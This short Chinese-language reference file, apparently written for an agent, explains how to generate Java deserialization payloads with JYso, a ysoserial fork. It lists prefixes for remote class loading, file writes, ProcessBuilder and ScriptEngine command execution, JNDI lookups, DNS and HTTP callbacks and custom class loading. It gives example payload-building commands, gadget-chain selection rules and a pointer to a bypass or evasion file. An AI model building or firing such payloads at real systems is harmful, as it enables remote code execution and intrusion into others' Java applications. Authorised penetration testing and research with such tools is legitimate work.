# ysoserial 载荷构造

## 何时读这个文件

- 需要 `-y -g -p` 生成 payload
- 需要确定参数前缀
- 需要输出 `.ser`
- 需要用 `LF-<class-file>` 加载自定义 class

## 最短流程

1. 选 `-g <gadget>`
2. 设计 `-p <parameter>`
3. 需要落盘时加 `-f <file>`
4. 需要绕过时看 `evasion-and-notes.md`

## 前缀语义

- `TS-<seconds>`：sleep 探测
- `RC-<url>#<class>`：远程类加载
- `WF-<path-b64>#<content-b64>`：文件写入
- `PB-lin-<cmd-b64>` / `PB-win-<cmd-b64>`：ProcessBuilder
- `SE-<payload-b64>`：ScriptEngine
- `DL-<domain>`：DNSLOG
- `HL-<url>`：HTTPLOG
- `BC-<bcel>`：BCEL
- `JD-<jndi-url>`：主动 JNDI lookup
- `LF-<class-file-path>`：自定义 class 文件装载
- 普通命令：默认 `Runtime.exec()`

## 示例

```bash
java -jar JYso-<version>.jar -y -g cc1 -p 'DL-xxx.org'
java -jar JYso-<version>.jar -y -g cc1 -p PB-lin-b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==
java -jar JYso-<version>.jar -y -g cc1 -p 'SE-b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA=='
java -jar JYso-<version>.jar -y -g cc1 -p 'JD-ldap://127.0.0.1:1389/Basic/Command/Base64/<cmd-b64>'
java -jar JYso-<version>.jar -y -g cc3 -p LF-/tmp/evil.class -f cc3.ser
```

## 参数补充

- `-f <file>`：写文件
- `-b64`：整体 Base64
- `-i`：继承 `AbstractTranslet`
- `-mcl`：Mozilla class loader
- `-ncs`：不用 `com.sun.* TemplatesImpl`
- `-rh`：ScriptEngine 用 Rhino
- `-dcfp <name>`：`DefineClassFromParameter` 参数名

## 选链原则

- 先按目标依赖选：`cc*`、`cb*`、`Spring*`、`Fastjson*`、`ROME*`、`C3P0*`
- 探测场景优先 `URLDNS`
- JNDI / JDBC 语义优先 `C3P0JNDI`、`C3P0JDBC`、`cb_JNDI`、`cb_JDBC`
- 不确定时先用 `-ga` 看当前构建实际支持列表
